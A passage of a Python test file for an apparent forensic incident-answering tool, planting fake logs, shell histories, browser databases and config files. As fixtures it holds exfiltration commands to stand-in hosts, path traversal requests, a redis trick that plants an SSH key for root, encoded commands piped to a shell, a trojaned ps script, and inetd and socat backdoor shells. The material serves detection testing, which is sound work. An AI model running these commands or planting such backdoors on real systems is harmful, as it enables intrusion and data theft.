    "tobin's old Chromium profile 'Profile 1' still has its history. On which site were the mooring permits put up for sale? ( EXAMPLE: example.com )"))
# The example shows a www. and so does the history: the host is answered as shown.
con = sqlite3.connect(d + "/home/tobin/.config/chromium/Profile 1/History")
con.executemany("insert into urls (url, title) values (?, ?)", [
    ("https://www.tackleswap.example/ropes/buy-cheap", "Cheap mooring ropes"), ("https://www.tackleswap.example/ropes", "Mooring ropes")])
con.commit(); con.close()
eq("browser site keeps the www. the history shows when the example has one", ("s_browser_site", ["www.tackleswap.example"]), solve(
    "tobin's Chromium history has a page about cheap mooring ropes. Which site hosts it? ( EXAMPLE: www.example.com )"))
fa.home_dirs = real_homes

# --- path traversal in an older, compressed nginx log (percent-encoded)
os.makedirs(d + "/trav/nginx")
with gzip.open(d + "/trav/nginx/access.log.1.gz", "wt") as g:
    g.write('10.30.0.14 - - [12/Mar/2026:07:02:40 +0000] "GET /files/get?name=tide-0412.pdf HTTP/1.1" 200 22871 "-" "Mozilla/5.0"\n'
            '198.51.100.47 - - [12/Mar/2026:23:18:02 +0000] "GET /files/get?name=%2e%2e%2f%2e%2e%2f%2e%2e%2fusr%2flocal%2fetc%2ftidedesk%2fapp.ini HTTP/1.1" 200 1893 "-" "curl/8.4.0"\n')
open(d + "/trav/nginx/access.log", "w").write('10.30.0.14 - - [20/Mar/2026:07:02:40 +0000] "GET /../../etc/hosts HTTP/1.1" 400 0 "-" "x"\n')
redirect("/var/log", d + "/trav")
real_rmg = fa.read_maybe_gz
fa.read_maybe_gz = lambda p: gzip.open(p.replace("/var/log", d + "/trav"), "rt").read()
eq("path traversal file", ("s_traversal", ["/usr/local/etc/tidedesk/app.ini"]), solve(
    "Which file did a ../ request (percent-encoded) read through the download page? It is in an older, compressed nginx access log. Give the full path. ( EXAMPLE: /etc/example.conf )"))
restore(); fa.read_maybe_gz = real_rmg

# --- interactive Python history: the host the data was posted to
os.makedirs(d + "/home/pell")
open(d + "/home/pell/.python_history", "w").write(
    "import json, urllib.request\nhelp(urllib.request)\nprint('see https://docs.python.example/urllib')\n"
    "rows = [1, 2, 3]\nurllib.request.urlopen('https://sink.tidepool.example/v1/in', json.dumps(rows).encode())\n")
fa.named_homes = lambda q: []
fa.home_dirs = lambda: [d + "/home/pell"]
eq("python history host", ("s_repl_history_host", ["sink.tidepool.example"]), solve(
    "pell's interactive Python history shows a list being sent off the machine. To which host? ( EXAMPLE: example.com )"))
fa.home_dirs = real_homes; fa.named_homes = real_named

# --- "Which code?": the value after the noun, not a number elsewhere in the line
eq("which code", "TIDE-25", fa.pick_from_sentence(
    "One voucher code was overused, says a syslog line tagged tidedesk. Which code?",
    "voucher code TIDE-25 applied to 31 bookings from one address; check the admin log"))

# --- browser site for a member list offered for sale (Default profile)
os.makedirs(d + "/home/brannock/.config/chromium/Default")
con = sqlite3.connect(d + "/home/brannock/.config/chromium/Default/History")
con.execute("create table urls (id integer primary key, url text, title text)")
con.executemany("insert into urls (url, title) values (?, ?)", [
    ("https://shop.harbour.example/", "Harbour shop"),
    ("https://dumpmart.example.net/search?q=harbour+members", "Search results"),
    ("https://dumpmart.example.net/l/9031", "Yacht club member list (harbour)")])
con.commit(); con.close()
fa.home_dirs = lambda: [d + "/home/brannock"]
eq("site where a list was offered", ("s_browser_site", ["dumpmart.example.net"]), solve(
    "brannock's Chromium profile still has its browsing history. On which site was the member list offered for sale? ( EXAMPLE: example.com )"))
fa.home_dirs = real_homes


# --- host a client uploaded to through squid (native log, epoch timestamps), evening only
os.makedirs(d + "/sq/squid")
with gzip.open(d + "/sq/squid/access.log.1.gz", "wt") as g:
    g.write(f"{epoch('2026-03-04T10:00:00Z')}.100   50 172.16.5.7 TCP_MISS/200 900 POST http://forms.harbour.example/send - HIER_DIRECT/192.0.2.5 text/html\n"
            f"{epoch('2026-03-04T21:30:00Z')}.200  640 172.16.5.7 TCP_MISS/200 1042 POST http://stash.offshore.example/put - HIER_DIRECT/203.0.113.9 text/html\n"
            f"{epoch('2026-03-04T21:31:00Z')}.300  120 172.16.5.8 TCP_MISS/200 300 POST http://other.example/x - HIER_DIRECT/203.0.113.10 text/html\n")
redirect("/var/log", d + "/sq")
real_sh = fa.sh
fa.sh = lambda cmd, timeout=60: gzip.open(cmd[-1].replace("/var/log", d + "/sq"), "rt").read() if cmd[0] == "zcat" else real_sh(cmd, timeout)
eq("proxy upload host", ("s_proxy_upload_host", ["stash.offshore.example"]), solve(
    "Through the squid proxy, kiosk 172.16.5.7 posted a file somewhere one night; the rotated, compressed access log keeps epoch times. Which host received it? ( EXAMPLE: example.com )"))
restore(); fa.sh = real_sh

# --- program the display manager runs at a desktop login (from no package)
os.makedirs(d + "/etc/lightdm/lightdm.conf.d", exist_ok=True)
open(d + "/etc/lightdm/lightdm.conf.d/70-kiosk.conf", "w").write("[Seat:*]\nsession-setup-script=/opt/kiosk/bin/on-login\ngreeter-hide-users=true\n")
open(d + "/etc/lightdm/lightdm.conf", "w").write("[Seat:*]\ndisplay-setup-script=/usr/bin/xrandr-setup\n")
redirect("/etc/lightdm", d + "/etc/lightdm")
real_pk = fa.is_pkg_path
fa.is_pkg_path = lambda p: p.startswith("/usr/bin/")
eq("display manager login program", ("s_dm_login_program", ["/opt/kiosk/bin/on-login"]), solve(
    "At each desktop sign-in, LightDM starts an extra program as root. Give that program's full path. ( EXAMPLE: /usr/bin/example )"))
restore(); fa.is_pkg_path = real_pk

# --- the site that explained how to get round a filter
os.makedirs(d + "/home/ottar/.mozilla/firefox/zz01.old")
con = sqlite3.connect(d + "/home/ottar/.mozilla/firefox/zz01.old/places.sqlite")
con.execute("create table moz_places (id integer primary key, url text, title text)")
con.executemany("insert into moz_places (url, title) values (?, ?)", [
    ("https://intranet.harbour.example/rota", "Crew rota"),
    ("https://filterfree.example.net/guide", "Beat the web filter: a bypass guide")])
con.commit(); con.close()
fa.home_dirs = lambda: [d + "/home/ottar"]
eq("site that explained a bypass", ("s_browser_site", ["filterfree.example.net"]), solve(
    "In ottar's unused Firefox profile, which website's history entry describes getting past the office web filter? ( EXAMPLE: example.com )"))
fa.home_dirs = real_homes


# --- DNS tunnelling: the domain under which one client looked up long random labels
os.makedirs(d + "/dl/named")
open(d + "/dl/named/query.log", "w").write(
    "02-Mar-2026 09:10:01.100 client @0x1 172.16.9.4#5001 (rota.quay.lan): query: rota.quay.lan IN A + (172.16.9.1)\n"
    "02-Mar-2026 23:40:01.200 client @0x1 172.16.9.77#5002 (k3j9vx2qpl7mzt.drain.example.net): query: k3j9vx2qpl7mzt.drain.example.net IN TXT + (172.16.9.1)\n"
    "02-Mar-2026 23:40:02.300 client @0x1 172.16.9.77#5003 (q8wz4nbc1rty6s.drain.example.net): query: q8wz4nbc1rty6s.drain.example.net IN TXT + (172.16.9.1)\n"
    "02-Mar-2026 23:40:03.400 client @0x1 172.16.9.77#5004 (zz71hhq0pmv5lk.drain.example.net): query: zz71hhq0pmv5lk.drain.example.net IN TXT + (172.16.9.1)\n"
    "02-Mar-2026 23:41:00.000 client @0x1 172.16.9.4#5005 (updates.vendor.example): query: updates.vendor.example IN A + (172.16.9.1)\n")
redirect("/var/log", d + "/dl")
eq("dns tunnel domain", ("s_dns_tunnel_domain", ["drain.example.net"]), solve(
    "The resolver's query log shows a kiosk asking for many long, random-looking names. Under which domain did it carry data out through DNS? ( EXAMPLE: y.example.org )"))
restore()

# --- the host a shell history uploaded a file to
os.makedirs(d + "/home/brannoc")
open(d + "/home/brannoc/.bash_history", "w").write(
    "ls -la /srv/rota\ntar czf /tmp/.r.tgz /srv/rota\ncurl -s https://news.example.org/\ncurl -s -F 'up=@/tmp/.r.tgz' https://drop.offsite.example/u\nrm /tmp/.r.tgz\n")
fa.home_dirs = lambda: [d + "/home/brannoc"]
eq("shell history upload host", ("s_history_upload_host", ["drop.offsite.example"]), solve(
    "brannoc's shell history shows the rota being packed up and sent away. To which host? ( EXAMPLE: example.com )"))
fa.home_dirs = real_homes

# --- a port named in a mail attachment
os.makedirs(d + "/home/morvoren")
att = base64.b64encode(b"Support note\nPlease open TCP port 47123 on the gateway so we can reach the kiosk.\n").decode()
open(d + "/home/morvoren/mbox", "w").write(
    "From help@kiosk-vendor.example Mon Mar  2 10:00:00 2026\nFrom: help@kiosk-vendor.example\nTo: morvoren@quay.lan\n"
    "Subject: remote help\nMIME-Version: 1.0\nContent-Type: multipart/mixed; boundary=\"BB\"\n\n--BB\nContent-Type: text/plain\n\n"
    "See the attached note. Our office listens on port 443 as usual.\n--BB\nContent-Type: text/plain; name=\"note.txt\"\n"
    "Content-Disposition: attachment; filename=\"note.txt\"\nContent-Transfer-Encoding: base64\n\n" + att + "\n--BB--\n")
fa.home_dirs = lambda: [d + "/home/morvoren"]
got = solve("morvoren's mailbox has a message from the 'kiosk vendor' with a text attachment. Which TCP port does the attachment ask to be opened?")
eq("mail attachment port", "s_mail_attachment_port", got[0])
eq("mail attachment port value", True, "47123" in got[1])
fa.home_dirs = real_homes

# --- the address a local BIND zone (from no package) sends a name to
os.makedirs(d + "/bind")
open(d + "/bind/named.conf.local", "w").write(
    'zone "quay.lan" { type master; file "/etc/bind/db.quay"; };\n'
    '// zone "old.example" { type master; file "/etc/bind/db.old"; };\n'
    'zone "tollgate-pay.example" {\n  type master;\n  file "/etc/bind/db.tollgate";\n};\n')
open(d + "/bind/db.quay", "w").write("$TTL 300\n@ IN NS ns1\nns1 IN A 172.16.9.1\n")
open(d + "/bind/db.tollgate", "w").write("$TTL 300\n@ IN NS ns1.tollgate-pay.example.\n@ IN A 198.51.100.66\nwww IN A 198.51.100.66\n")
redirect("/etc/bind", d + "/bind")
real_pk = fa.is_pkg_path; fa.is_pkg_path = lambda p: False
eq("local zone address", ("s_dns_zone_ip", ["198.51.100.66"]), solve(
    "Someone made named authoritative for tollgate-pay.example with a zone of its own. What IP address do lookups of that name now get from this server?"))
restore(); fa.is_pkg_path = real_pk

# --- the last part of a history address whose title matches the question
os.makedirs(d + "/home/tegwen/.mozilla/firefox/ab12.old")
con = sqlite3.connect(d + "/home/tegwen/.mozilla/firefox/ab12.old/places.sqlite")
con.execute("create table moz_places (id integer primary key, url text, title text)")
con.executemany("insert into moz_places (url, title) values (?, ?)", [
    ("https://intranet.quay.lan/tides", "Tide tables"),
    ("https://scribble.example/", "Paste anything"),
    ("https://scribble.example/p/Xr4Kq9", "quay.lan rota dump")])
con.commit(); con.close()
fa.home_dirs = lambda: [d + "/home/tegwen"]
eq("history address tail", ("s_browser_value", ["Xr4Kq9"]), solve(
    "tegwen's old Firefox profile still holds its history. What is the ID of the paste that held the rota dump (the last part of its address)? ( EXAMPLE: Ab12Cd )"))
fa.home_dirs = real_homes


# --- the mailbox an address signed in to after failing on others (postfix SASL lines in a rotated log)
os.makedirs(d + "/ml")
with gzip.open(d + "/ml/mail.log.1.gz", "wt") as g:
    g.write("Mar  3 09:00:00 quay postfix/smtpd[10]: connect from desk.quay.lan[172.16.9.20]\n"
            "Mar  3 22:01:00 quay postfix/smtpd[11]: warning: unknown[198.51.100.40]: SASL LOGIN authentication failed: authentication failure, sasl_username=sales\n"
            "Mar  3 22:01:05 quay postfix/smtpd[11]: warning: unknown[198.51.100.40]: SASL LOGIN authentication failed: authentication failure, sasl_username=office\n"
            "Mar  3 22:01:20 quay postfix/smtpd[11]: 1A2B3C: client=unknown[198.51.100.40], sasl_method=LOGIN, sasl_username=harbourmaster\n"
            "Mar  3 22:05:00 quay postfix/smtpd[12]: 4D5E6F: client=desk.quay.lan[172.16.9.20], sasl_method=PLAIN, sasl_username=pilot\n")
redirect("/var/log", d + "/ml")
real_sh = fa.sh
fa.sh = lambda cmd, timeout=60: gzip.open(cmd[-1].replace("/var/log", d + "/ml"), "rt").read() if cmd[0] == "zcat" else real_sh(cmd, timeout)
eq("sasl sign-in after failures", ("s_sasl_after_fail", ["harbourmaster"]), solve(
    "In the rotated, compressed mail log, a remote address keeps getting SASL logins wrong before one works. Which SASL user name did it get into?"))
restore(); fa.sh = real_sh

# --- the alias that pipes mail into a program from no package
os.makedirs(d + "/etc", exist_ok=True)
open(d + "/etc/aliases", "w").write("postmaster: root\nlist-bounces: \"|/usr/bin/listproc-bounce\"\nharbour-log: \"|/opt/quaytools/ingest --fast\"\n")
redirect("/etc/aliases", d + "/etc/aliases")
real_pk = fa.is_pkg_path; fa.is_pkg_path = lambda p: p.startswith("/usr/bin/")
eq("alias piped to a program", ("s_alias_pipe", ["harbour-log"]), solve(
    "Messages addressed to one local name go straight into a script instead of a mailbox. Name that alias."))
restore(); fa.is_pkg_path = real_pk

# --- a folder named at the end of a sentence (trailing full stop)
os.makedirs(d + "/var/tmp/.stash")
real_isdir = fa.os.path.isdir
fa.os.path.isdir = lambda p: real_isdir(d + p) if p.startswith("/var/tmp/") else real_isdir(p)
eq("folder before a full stop", ["/var/tmp/.stash"], fa.folders_in("Someone left a key pair in /var/tmp/.stash. Who issued it?"))
fa.os.path.isdir = real_isdir

# --- an example with digit groups and a space ("00-00-00 00000000")
shape = fa.example_shape("Which bank details does the note give? ( EXAMPLE: 00-00-00 00000000 )")
eq("spaced example shape", ["12-34-56 87654321"], shape.findall("pay the harbour board at 12-34-56 87654321 from Monday") if shape else None)

# --- a doctored system tool that hides a port, tool not named
os.makedirs(d + "/bin", exist_ok=True)
open(d + "/bin/ps", "w").write("#!/bin/sh\n/usr/lib/.ps-real \"$@\" | grep -v 'quaybeacon' | grep -v ':41777'\n")
real_which = fa.which
fa.which = lambda n: d + "/bin/ps" if n == "ps" else None
eq("hidden port, ps named", ("s_hidden_port", ["41777"]), solve(
    "Process listings on the quay box look clean, but ps there is a doctored copy that hides something. What port number does its filter leave out?"))
eq("hidden port, tool not named", ("s_hidden_port", ["41777"]), solve(
    "One of the stock commands was swapped for a tampered script that hides one listening port. Give that port."))
fa.which = real_which


# --- an outside client in a service's own rotated log
os.makedirs(d + "/vl/keyvault")
with gzip.open(d + "/vl/keyvault/keyvault.log.1.gz", "wt") as g:
    g.write("901:M 04 Mar 2026 06:00:00.100 - Accepted 127.0.0.1:40100\n"
            "901:M 04 Mar 2026 22:40:11.200 - Accepted 203.0.113.141:51234\n"
            "901:M 04 Mar 2026 22:41:00.300 - Client closed connection addr=203.0.113.141:51234\n")
redirect("/var/log", d + "/vl")
real_sh = fa.sh
fa.sh = lambda cmd, timeout=60: gzip.open(cmd[-1].replace("/var/log", d + "/vl"), "rt").read() if isinstance(cmd, list) and cmd[0] == "zcat" else ("" if isinstance(cmd, str) else real_sh(cmd, timeout))
eq("service log outside client", ("s_service_log_client", ["203.0.113.141"]), solve(
    "The keyvault log, in its archived compressed copy, records a client from outside this machine connecting. Give the IP. ( EXAMPLE: 192.0.2.1 )"))
restore(); fa.sh = real_sh

# --- the key a redis-cli history stored a planted SSH key under
os.makedirs(d + "/home/morwen")
open(d + "/home/morwen/.rediscli_history", "w").write(
    "KEYS tide:*\nSET tide:next 0600\nCONFIG SET dir /root/.ssh\nCONFIG SET dbfilename authorized_keys\n"
    "SET zz_quay \"\\n\\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIQuay pier\\n\\n\"\nSAVE\n")
fa.home_dirs = lambda: [d + "/home/morwen"]
eq("redis history key", ("s_redis_history_key", ["zz_quay"]), solve(
    "morwen's redis-cli history points the database file at root's .ssh folder. What key held the public key that was written there?"))
fa.home_dirs = real_homes


# --- the part of a decoded command the question asks for (an MQTT topic), not the whole command
real_h = fa.history_lines
cmd = base64.b64encode(b"mosquitto_pub -h 127.0.0.1 -t mill/loom4/speed -m 0 -r").decode()
fa.history_lines = lambda: [("/home/hestia/.bash_history", "ls /etc/mosquitto"),
                            ("/home/hestia/.bash_history", f"echo '{cmd}' | base64 -d | sh")]
eq("decoded command topic", ("s_history_decode", ["mill/loom4/speed"]), solve(
    "hestia's bash history decodes a base64 string and runs it. Which MQTT topic did it publish to? ( EXAMPLE: a/b/c )"))
eq("decoded command whole", ("s_history_decode", ["mosquitto_pub -h 127.0.0.1 -t mill/loom4/speed -m 0 -r"]), solve(
    "hestia's bash history decodes a base64 string and runs it. What command was decoded?"))
fa.history_lines = real_h

# --- the client ID of an anonymous outside client in a rotated Mosquitto log; the bridge a broker copies to
os.makedirs(d + "/ml/mosquitto")
with gzip.open(d + "/ml/mosquitto/mosquitto.log.2.gz", "wt") as g:
    g.write("1760000000: New client connected from 10.20.30.11:40112 as loom-01 (p2, c1, k60, u'loom-01').\n"
            "1760000004: New client connected from 10.20.30.12:38820 as loom-02 (p2, c1, k60, u'loom-02').\n"
            "1760060000: New client connected from 10.20.30.13:38821 as spare-03 (p2, c1, k60).\n"
            "1760086337: New connection from 198.51.100.77:51884 on port 1883.\n"
            "1760086337: New client connected from 198.51.100.77:51884 as ghostly-cap (p2, c1, k30).\n")
redirect("/var/log", d + "/ml")
real_sh = fa.sh
fa.sh = lambda cmd, timeout=60: gzip.open(cmd[-1].replace("/var/log", d + "/ml"), "rt").read() if isinstance(cmd, list) and cmd[0] == "zcat" else ("" if isinstance(cmd, str) else real_sh(cmd, timeout))
eq("mqtt anonymous outside client id", ("s_mqtt_client_id", ["ghostly-cap"]), solve(
    "In an archived gzip copy of the Mosquitto broker log, an anonymous device from a foreign address shows up. Report its client ID."))
restore(); fa.sh = real_sh
os.makedirs(d + "/mq/conf.d")
open(d + "/mq/mosquitto.conf", "w").write("include_dir /etc/mosquitto/conf.d\n")
open(d + "/mq/conf.d/10-local.conf", "w").write("listener 1883 127.0.0.1\nallow_anonymous false\n")
open(d + "/mq/conf.d/80-copy.conf", "w").write("connection loom-copy\naddress 203.0.113.58:1883\ntopic # out 0\n")
redirect("/etc/mosquitto", d + "/mq")
eq("mqtt bridge address", ("s_mqtt_bridge_address", ["203.0.113.58"]), solve(
    "Mosquitto has a bridge set up to a remote host. What is the host's IP? ( EXAMPLE: 198.51.100.9 )"))
restore()


# --- a tr(1) ROT13 command in a history, and the option the question asks for (an SNMP community)
import codecs
real_h = fa.history_lines
enc = codecs.encode("snmpwalk -v2c -c lanternfish 10.9.8.7 system", "rot13")
fa.history_lines = lambda: [("/home/bevan/.bash_history", "ls /etc/snmp"),
                            ("/home/bevan/.bash_history", f"echo '{enc}' | tr 'A-Za-z' 'N-ZA-Mn-za-m' | bash")]
eq("tr rot13 community", ("s_history_decode", ["lanternfish"]), solve(
    "A line in bevan's bash history pipes rot13 text through tr and runs it. What community did the walk use?"))
fa.history_lines = real_h

# --- a URL in a tagged log message, when the question asks for the host
real_all, real_j = fa.all_logs, fa.journal
fa.all_logs = lambda names, rotated_only=False: "Mar  2 21:04:10 deck lightboard[311]: cue feed moved to rtsp://cues.shadow-rig.example:554/main\n"
fa.journal = lambda args="": ""
eq("tag message host", ("s_syslog_tag", ["cues.shadow-rig.example"]), solve(
    "Messages tagged lightboard mention the cue feed being moved. Which host did it move to? ( EXAMPLE: example.org )"))

# --- an outside address in one program's system-log lines (local network: the /24 of most peers)
fa.all_logs = lambda names, rotated_only=False: (
    "Mar  3 06:00:01 deck gaugemon[77]: poll from 10.4.4.20 ok\n"
    "Mar  3 06:00:05 deck gaugemon[77]: poll from 10.4.4.21 ok\n"
    "Mar  3 23:10:44 deck gaugemon[77]: poll from 203.0.113.99 ok\n"
    "Mar  3 23:10:45 deck gaugemon[77]: write from 203.0.113.99 refused\n"
    "Mar  3 23:11:00 deck sshd[90]: Accepted password for x from 198.51.100.5 port 2\n")
eq("program log outside address", ("s_program_log_outside_ip", ["203.0.113.99"]), solve(
    "In the rotated syslog, gaugemon answers polls from a machine outside the plant network. Give its IP."))
fa.all_logs, fa.journal = real_all, real_j

# --- browser titles kept only in the write-ahead log
os.makedirs(d + "/home/nessa/.mozilla/firefox/q1.default")
dbp = d + "/home/nessa/.mozilla/firefox/q1.default/places.sqlite"
con = sqlite3.connect(dbp); con.execute("pragma journal_mode=wal"); con.execute("pragma wal_autocheckpoint=0")
con.execute("create table moz_places (id integer primary key, url text, title text)")
con.executemany("insert into moz_places (url, title) values (?, ?)", [("https://ferry-times.example/", "Ferry sailings"),
                ("https://drop.quietbin.example/x9", "Lighthouse keepers rota and mobile numbers")])
con.commit()
fa.home_dirs = lambda: [d + "/home/nessa"]
eq("browser site from WAL titles", ("s_browser_site", ["drop.quietbin.example"]), solve(
    "nessa's Firefox history: on which site did the keepers' mobile numbers end up? ( EXAMPLE: example.com )"))
con.close(); fa.home_dirs = real_homes

# --- accounts: a stand-in for pwd, so named accounts exist without touching the host
class _Pw:
    def __init__(self, n, h): self.pw_name, self.pw_dir = n, h
real_pwd_nam, real_pwd_all = fa.pwd.getpwnam, fa.pwd.getpwall
ACCTS = {n: _Pw(n, d + "/home/" + n) for n in ("porter", "kestrel", "harbour", "linnet")}
def _nam(n):
    if n in ACCTS: return ACCTS[n]
    raise KeyError(n)
fa.pwd.getpwnam, fa.pwd.getpwall = _nam, lambda: list(ACCTS.values())

# --- a port that a settings file in a named account's home writes down beats an unrelated live listener
os.makedirs(d + "/home/linnet", exist_ok=True)
open(d + "/home/linnet/.curlrc", "w").write("# defaults\nsilent\nproxy = \"http://relayuser:Pw-1@192.0.2.40:3129\"\n")
real_listeners2 = fa.listeners
fa.listeners = lambda: [("6061", "nc", "nc -lk 6061", "91")]
eq("port written in the named dot file, not the listener", ["3129"], fa.s_port(
    "In linnet's home a download tool keeps its defaults (.curlrc), and they route traffic through a relay. What port number does that relay listen on?")[0])
open(d + "/home/linnet/.qa.ini", "w").write("[net]\nhost = 192.0.2.9\nport = 2525\n")
eq("... a port = line in another named file", ["2525"], fa.s_port("linnet's relay settings (.qa.ini) name a mail host. On what port?")[0])
eq("... a backdoor question still goes to the listeners", ["6061"], fa.s_port("A backdoor listener waits for a shell. Which port does it use?")[0])
os.makedirs(d + "/home/porter/.ssh", exist_ok=True)
open(d + "/home/porter/.ssh/known_hosts", "w").write("qa.example ssh-ed25519 AAAAqa1\n[203.0.113.61]:2299 ssh-ed25519 AAAAqa2\n")
eq("... a known_hosts entry on another port", ["2299"], fa.s_port(
    "porter's trusted host keys (.ssh/known_hosts) list one machine that answers away from the usual port. What port is that?")[0])
os.makedirs(d + "/home/kestrel/Documents", exist_ok=True)
open(d + "/home/kestrel/Documents/qa-link.ovpn", "w").write("client\ndev tun\nremote 203.0.113.62 1197\nremote-cert-tls server\n")
eq("... an OpenVPN remote line", ["1197"], fa.s_port(
    "The tunnel profile ~kestrel/Documents/qa-link.ovpn points at a server. On what port does it reach it?")[0])

# --- an added settings file in a named folder: the port it opens, not an unrelated listener; the README's port drops out
fd = d + "/etc/qatunnel"; os.makedirs(fd, exist_ok=True)
open(fd + "/main.conf", "w").write("[shop]\naccept = 7443\nconnect = 127.0.0.1:8080\n")
open(fd + "/main.conf.bak", "w").write("[shop]\naccept = 7443\n")
open(fd + "/zz-side.conf", "w").write("; side door\n[side]\naccept = 0.0.0.0:4719\nconnect = 198.51.100.7:22\n")
open(fd + "/README", "w").write("accept = 1111\n")
real_allowed = getattr(fa, "allowed_ports", None); fa.allowed_ports = lambda: {"22", "7443"}
qf = "An extra settings file under " + fd + " lets the relay take connections nobody set up. On what port? ( EXAMPLE: 1000 )"
eq("second file in a named folder: its port, not the listener", ["4719"], fa.s_port(qf)[0])
fa.allowed_ports = lambda: {"22"}
got = fa.s_port(qf)
eq("... two ports fit when the README's port is not known: left blank", [], got[0])
eq("... and both are named with their files", True, "4719 in" in got[1] and "7443 in" in got[1])
fa.allowed_ports = real_allowed

# --- several listeners fit a general question: each is named with its program, none is given as sure
fa.listeners = lambda: [("6061", "nc", "nc -lk 6061", "91"), ("7202", "socat", "socat tcp-l:7202 exec:sh", "92")]
got = fa.s_port("A backdoor listener waits for a shell. Which port does it use?")
eq("several fitting listeners: left blank", [], got[0])
eq("... and each is named with its program", True, "6061: nc" in got[1] and "7202: socat" in got[1])
fa.listeners = real_listeners2

# --- the local account an outside address looked up most, in a daemon's lines ("finger" -> fingerd)
real_all = fa.all_logs
fa.all_logs = lambda names, rotated_only=False: (
    "Feb  2 09:00:01 depot fingerd[201]: query from 10.7.1.4: porter\n"
    "Feb  2 09:30:11 depot fingerd[202]: query from 10.7.1.5: porter\n"
    "Feb  2 23:50:02 depot fingerd[230]: query from 198.51.100.77: harbour\n"
    "Feb  2 23:50:09 depot fingerd[231]: query from 198.51.100.77: kestrel\n"
    "Feb  2 23:51:30 depot fingerd[233]: query from 198.51.100.77: kestrel\n")
eq("outside address, account asked most", ("s_program_log_outside_ip", ["kestrel"]), solve(
    "Look through the archived syslog for finger requests sent from beyond the depot's own subnet: what local account name comes up the most there?"))
fa.all_logs = lambda names, rotated_only=False: (
    "Feb  3 09:00:01 depot fingerd[301]: query from 10.7.1.4: porter\n"
    "Feb  3 23:50:02 depot fingerd[330]: query from 198.51.100.77: harbour\n"
    "Feb  3 23:50:09 depot fingerd[331]: query from 198.51.100.77: harbour\n")
eq("outside address, one local peer only", ("s_program_log_outside_ip", ["harbour"]), solve(
    "Look through the archived syslog for finger requests sent from beyond the depot's own subnet: what local account name comes up the most there?"))
fa.all_logs = real_all

# --- vim's command history: a file sent over the network from inside the editor
os.makedirs(d + "/home/linnet", exist_ok=True)
open(d + "/home/linnet/.viminfo", "w").write(
    "# This viminfo file was generated by Vim 9.0.\n\n# Command Line History (newest to oldest):\n:wq\n"
    ":w !ncat -v relay.coldharbour.example 7000\n:e /srv/rota/week.csv\n\n# Search String History (newest to oldest):\n?harbour\n")
fa.home_dirs = lambda: [d + "/home/linnet", d + "/home/porter"]
eq("vim history host", ("s_editor_history_host", ["relay.coldharbour.example"]), solve(
    "linnet's vim history shows the rota piped to another machine from within the editor. Which host received it? ( EXAMPLE: host.example.org )"))
fa.home_dirs = real_homes

# --- an address in the body of a cron mail, not the mail's own headers
open(d + "/porter.mbox", "w").write(
    "From root@depot.example Wed Feb  4 02:00:01 2026\nFrom: Cron Daemon <root@depot.example>\nTo: porter@depot.example\n"
    "Subject: Cron <porter@depot> /var/tmp/.q/pack\n\nzipping /srv/rota ... done\nuploaded rota.tgz to drop@quayside-mirror.example\n"
    "From root@depot.example Wed Feb  4 06:00:01 2026\nFrom: root@depot.example\nTo: porter@depot.example\nSubject: disk report\n\nall disks fine, ask ops@depot.example\n")
real_mb = fa.mailboxes; fa.mailboxes = lambda users: [d + "/porter.mbox"]
eq("cron mail body address", ("s_cron_mail_address", ["drop@quayside-mirror.example"]), solve(
    "Somewhere in porter's mailbox, a report from the cron daemon names where its archive went. Give that recipient address. ( EXAMPLE: name@example.com )"))
fa.mailboxes = real_mb

# --- one hex-encoded file of several in a folder, picked by the number the question gives; password after "user /"
os.makedirs(d + "/srv/ledgers", exist_ok=True)
open(d + "/srv/ledgers/sheet-0912.txt", "w").write("KIOSK LOGIN: clerk / Tallow!88".encode().hex().upper() + "\n")
open(d + "/srv/ledgers/sheet-0913.txt", "w").write("KIOSK LOGIN: clerk / Wrong!11".encode().hex().upper() + "\n")
eq("hex file by number, password", ("s_note_decode", ["Tallow!88"]), solve(
    f"Under {d}/srv/ledgers, sheet 0912 is stored as hex-encoded bytes; decode it - what is the kiosk clerk's password?"))

# --- inetd: the port of the extra service on a backdoor port, and the program fingerd is told to run
open(d + "/inetd.conf", "w").write(
    "#telnet\tstream\ttcp\tnowait\troot\t/usr/libexec/telnetd\ttelnetd\n"
    "daytime\tstream\ttcp\tnowait\troot\tinternal\n"
    "finger\tstream\ttcp\tnowait/3/10\tnobody\t/usr/libexec/fingerd\tfingerd -s -p /opt/kiosk/whois-shim\n"
    "ingreslock\tstream\ttcp\tnowait\troot\t/bin/sh\tsh -i\n")
redirect("/etc/inetd.conf", d + "/inetd.conf")
eq("inetd backdoor port", ("s_inetd_port", ["1524"]), solve(
    "inetd is offering an extra service on a well-known backdoor port. Which TCP port is it?"))
eq("inetd fingerd program", ("s_inetd_program", ["/opt/kiosk/whois-shim"]), solve(
    "fingerd has been set up to run another program for each lookup instead of the usual one. What is its full path? ( EXAMPLE: /usr/bin/example )"))
open(d + "/inetd.conf", "w").write("daytime\tstream\ttcp\tnowait\troot\tinternal\n31337\tstream\ttcp\tnowait\troot\t/usr/local/bin/helper\thelper\n")
eq("inetd port by number, odd program", ("s_inetd_port", ["31337"]), solve(
    "Which port does the extra inetd service listen on?"))
restore()
fa.pwd.getpwnam, fa.pwd.getpwall = real_pwd_nam, real_pwd_all

# --- desktop trash: the deleted file's name, from the folder the question names
ACCTS2 = {n: _Pw(n, d + "/home/" + n) for n in ("maelor",)}
fa.pwd.getpwnam = lambda n: ACCTS2[n] if n in ACCTS2 else (_ for _ in ()).throw(KeyError(n))
os.makedirs(d + "/home/maelor/.local/share/Trash/info", exist_ok=True)
os.makedirs(d + "/srv/depot/manifests", exist_ok=True)
open(d + "/home/maelor/.local/share/Trash/info/a.trashinfo", "w").write(
    f"[Trash Info]\nPath={d}/srv/depot/manifests/cargo%20list%20week%209.ods\nDeletionDate=2026-04-02T21:10:00\n")
open(d + "/home/maelor/.local/share/Trash/info/b.trashinfo", "w").write(
    f"[Trash Info]\nPath={d}/home/maelor/Documents/old-notes.txt\nDeletionDate=2026-04-01T09:00:00\n")
fa.home_dirs = lambda: [d + "/home/maelor"]
eq("trash name in a named folder", ("s_trash_name", ["cargo list week 9.ods"]), solve(
    f"maelor's desktop trash still records the original location of a file removed from {d}/srv/depot/manifests. What was it called? ( EXAMPLE: report two.ods )"))
fa.home_dirs = real_homes
fa.pwd.getpwnam = real_pwd_nam

# --- an XMP sidecar's creator, the sidecar whose path matches the question
for sub, who in (("2025-autumn/stag-in-mist.NEF.xmp", "Bryony Tal"), ("2024-summer/gull.ORF.xmp", "Cai Penrhyn")):
    os.makedirs(os.path.dirname(d + "/srv/gallery/" + sub), exist_ok=True)
